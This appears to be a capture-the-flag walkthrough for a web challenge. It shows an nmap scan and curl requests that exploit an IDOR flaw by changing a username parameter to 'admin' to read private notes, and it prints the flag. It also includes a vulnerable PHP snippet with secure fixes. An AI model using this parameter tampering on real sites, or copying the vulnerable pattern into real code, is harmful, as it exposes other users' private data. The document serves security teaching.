

<br>

<div align="center">
  <h1>🔓 Broken Access Control Walkthrough 🔓</h1>
  <p><b>Platform:</b> Pentest Garage | <b>Category:</b> Web Security | <b>Difficulty:</b> Medium | <b>Points:</b> 200</p>
  <p><i>Date Completed: 13 October 2026</i></p>
</div>

---

## 🎯 Objective
> **Some resources aren't as well protected as they should be. Explore the application and discover how improper authorization checks allow access to restricted functionality and sensitive data.**

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_02-25-00.png" alt="Challenge Overview" width="750px">
  <br><i>Figure 0: Pentest Garage challenge overview and target details.</i>
</div>

<br>

## 🛠️ Tools Used
| Tool | Purpose |
| :--- | :--- |
| **Nmap** | Network port scanning, service detection, and OS fingerprinting. |
| **cURL** | Command-line HTTP client for sending requests, managing session cookies, and automating endpoints. |
| **Web Browser** | Initial connectivity testing and endpoint inspection. |
| **Grep / Regex** | Parsing responses and automated extraction of the CTF flag. |

<br>

---

## 🔍 1. Reconnaissance & Service Enumeration

### 🌐 Target Connectivity & Initial Scan
We begin by verifying connectivity to the target domain (`ctf-amar2244-broken-access-control-e51b79ae.challenges.pentestgarage.com`). During initial startup, the Nginx reverse proxy reported a temporary 503 gateway status before the containerized backend fully initialized:

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_03-31-44.png" alt="503 Service Unavailable" width="750px">
  <br><i>Figure 1: Target reverse proxy spinning up.</i>
</div>

<br>

Once active, an **Nmap** version and default script scan was executed:

```bash
nmap -sV -sC -p 80 --open -oN nmap.txt -oX nmap.xml ctf-amar2244-broken-access-control-e51b79ae.challenges.pentestgarage.com
```

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_03-45-31.png" alt="Nmap Scan Results" width="750px">
  <br><i>Figure 2: Nmap scan output highlighting HTTP services and session cookies.</i>
</div>

### 📋 Port Scan Findings:
- **Port 80/tcp (HTTP):** Nginx reverse proxy serving a web application titled `"BROKEN ACCESS CONTROL"`.
- **Port 443/tcp (HTTPS):** Kubernetes Ingress TLS endpoint.
- **Session Tracking:** Identifies PHP backend issuing `PHPSESSID` cookies without the `HttpOnly` flag.

<br>

---

## 🔍 2. Application Enumeration & Flow Analysis

### 🚪 Root & Login Endpoint Analysis
We probe the root path and authentication endpoint using `curl -i`:

```bash
curl -i "$TARGET/"
```

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_03-45-57.png" alt="Root Endpoint Response" width="750px">
  <br><i>Figure 3: Inspecting the root landing page and login/registration form.</i>
</div>

The application renders a Bootstrap-styled form submitting via `POST` to `/index.php` with fields for `username` and `password`, offering two action triggers: **Login** and **Register**.

```bash
curl -i "$TARGET/index.php"
```

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_03-46-20.png" alt="Index Endpoint Enumeration" width="750px">
  <br><i>Figure 4: Enumerating /index.php authentication handlers.</i>
</div>

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_03-46-47.png" alt="Index Endpoint Verification" width="750px">
  <br><i>Figure 4b: Verifying form parameters and response headers on /index.php.</i>
</div>

<br>

### 👤 Account Registration & Dashboard Access
We register and log in with a low-privileged test user account (`ctfuser_24277`), saving our session cookie to `cookies.txt`. Accessing `/dashboard.php` reveals the user portal:

```bash
curl -i -b cookies.txt "$TARGET/dashboard.php"
```

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_03-47-07.png" alt="Authenticated Dashboard" width="750px">
  <br><i>Figure 5: Authenticated dashboard interface for ctfuser_24277.</i>
</div>

**Dashboard Capabilities:**
1. **Hello ctfuser_24277:** Welcomes the authenticated user.
2. **Note Storage:** Form with a `<textarea name="note">` submitting via `POST` with `name="add"`.
3. **Note Retrieval:** Submit button `name="view_notes"` labeled *"See ALL Notes"*.

<br>

### 📝 Testing Note Submission
We verify normal functionality by submitting a test note:

```bash
curl -i -b cookies.txt -X POST "$TARGET/dashboard.php" \
  --data-urlencode 'note=My walkthrough test note' \
  --data-urlencode 'add=1'
```

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_03-47-32.png" alt="Add Note Success" width="750px">
  <br><i>Figure 6: Successful note creation confirmation message.</i>
</div>

The application responds with `<div class="alert alert-success">Note added successfully</div>`, confirming valid database persistence.

<br>

---

## 🕵️ 3. Vulnerability Discovery: Insecure Direct Object Reference (IDOR)

When requesting to view notes by triggering `view_notes=1`, the application issues a redirect or direct request to `/posts.php`:

```bash
curl -i -b cookies.txt "$TARGET/posts.php?username=ctfuser_24277"
```

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_03-48-07.png" alt="User Notes Request" width="750px">
  <br><i>Figure 7: Retrieving private notes via the user-supplied username parameter.</i>
</div>

### ⚠️ Flaw Identification:
Notice the URL structure:
```text
/posts.php?username=ctfuser_24277
```
Instead of determining note ownership strictly from the server-side session variable (`$_SESSION['username']`), the application directly accepts an untrusted client parameter (`$_GET['username']`) to filter and display sensitive records.

This is a classic **Broken Access Control / Insecure Direct Object Reference (IDOR)** vulnerability:
- **No authorization barrier** checks whether the requesting user actually owns the records associated with the requested `username`.
- Any user who can authenticate can theoretically supply arbitrary usernames to view private data belonging to other accounts.

<br>

---

## ⚡ 4. Exploitation: Accessing Administrator Notes

### 🔓 Tampering with the Object Reference
To exploit this vulnerability, we substitute our username with the known administrative account name `admin`:

```bash
curl -i -b cookies.txt "$TARGET/posts.php?username=admin"
```

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_03-48-33.png" alt="Admin Notes Leaked" width="750px">
  <br><i>Figure 8: Exploiting IDOR to access private administrator notes and uncover the flag.</i>
</div>

**Exploitation Findings:**
- The application executes the query for `admin` without verifying if `ctfuser_24277` is authorized to read admin records.
- The returned page greets the session holder (`Hello ctfuser_24277`), but renders all notes belonging to `admin`.
- Embedded within the administrator's notes is the CTF flag: `ctf{br0k3n_acc3ss_c0ntr0l_l3ads_t0_IDOR}`!

<br>

### 🤖 Automated Flag Extraction
We can cleanly extract the flag in one automated CLI pipeline using `curl` and `grep`:

```bash
curl -sS -b cookies.txt "$TARGET/posts.php?username=admin" | grep -oE 'ctf\{[^}]+\}'
```

<div align="center">
  <img src="/images/walkthroughs/pg-broken-access-control/Screenshot_2026-10-13_03-48-52.png" alt="Automated Flag Extraction" width="750px">
  <br><i>Figure 9: Automated extraction of the flag using regex pattern matching.</i>
</div>

<br>

---

## 🏁 5. Flag

```text
ctf{br0k3n_acc3ss_c0ntr0l_l3ads_t0_IDOR}
```

<br>

---

## 🛡️ 6. Vulnerability Analysis & Remediation

<details>
<summary><b>Click to expand In-Depth Root Cause & Remediation Guide</b></summary>
<br>

### 📌 Root Cause
The web application exhibits **Improper Authorization / Insecure Direct Object Reference (IDOR)** classified under **OWASP Top 10 A01:2021 — Broken Access Control**.

In PHP, the backend vulnerable code likely resembles:
```php
// VULNERABLE IMPLEMENTATION
$requested_user = $_GET['username']; // Directly trusted from user input!
$query = "SELECT note FROM notes WHERE username = ?";
$stmt = $pdo->prepare($query);
$stmt->execute([$requested_user]);
$notes = $stmt->fetchAll();
```
Because the application does not verify whether `$_SESSION['username'] === $_GET['username']` (or if the user holds administrative permissions), any authenticated user can view any other user's confidential records simply by modifying the URL parameter.

---

### 🔒 Remediation Strategies

1. **Derive Identity Exclusively from Authenticated Session:**
   Never rely on user-controllable request parameters (`GET` or `POST`) to determine the identity of the resource owner.
   ```php
   // SECURE IMPLEMENTATION
   $current_user = $_SESSION['username']; // Cryptographically validated session
   $query = "SELECT note FROM notes WHERE username = ?";
   $stmt = $pdo->prepare($query);
   $stmt->execute([$current_user]);
   $notes = $stmt->fetchAll();
   ```

2. **Enforce Role-Based Access Control (RBAC):**
   If an administrator interface genuinely needs to view other users' notes, strictly verify that the active session possesses administrator privileges before processing:
   ```php
   if (isset($_GET['username'])) {
       if (!isset($_SESSION['is_admin']) || $_SESSION['is_admin'] !== true) {
           http_response_code(403);
           die("403 Forbidden: You do not have permission to view this resource.");
       }
       $target_user = $_GET['username'];
   }
   ```

3. **Adopt Indirect Reference Maps or Non-Predictable Identifiers:**
   Where object references must be exposed, utilize random UUIDs or session-specific indirect references rather than predictable sequential numbers or usernames.

4. **Return Appropriate HTTP Status Codes:**
   Always return `401 Unauthorized` or `403 Forbidden` when access control checks fail, rather than silently degrading or revealing unauthorized data.

</details>

<br>

---

## 🧠 7. Key Learnings & Takeaways
- **URL Parameters Are Not Access Tokens:** Parameters like `?id=`, `?user=`, or `?username=` must never be blindly trusted to establish authorization.
- **Session Independence Flaws:** The presence of authentication (logging in) does not imply authorization (having permission to view a specific record).
- **Automation Efficiency:** Rapid testing of IDOR vulnerabilities using cURL and cookie jars allows systematic parameter fuzzing and instant proof-of-concept verification.

---
<div align="center">
  <i>Walkthrough compiled successfully on 13 October 2026.</i>
</div>
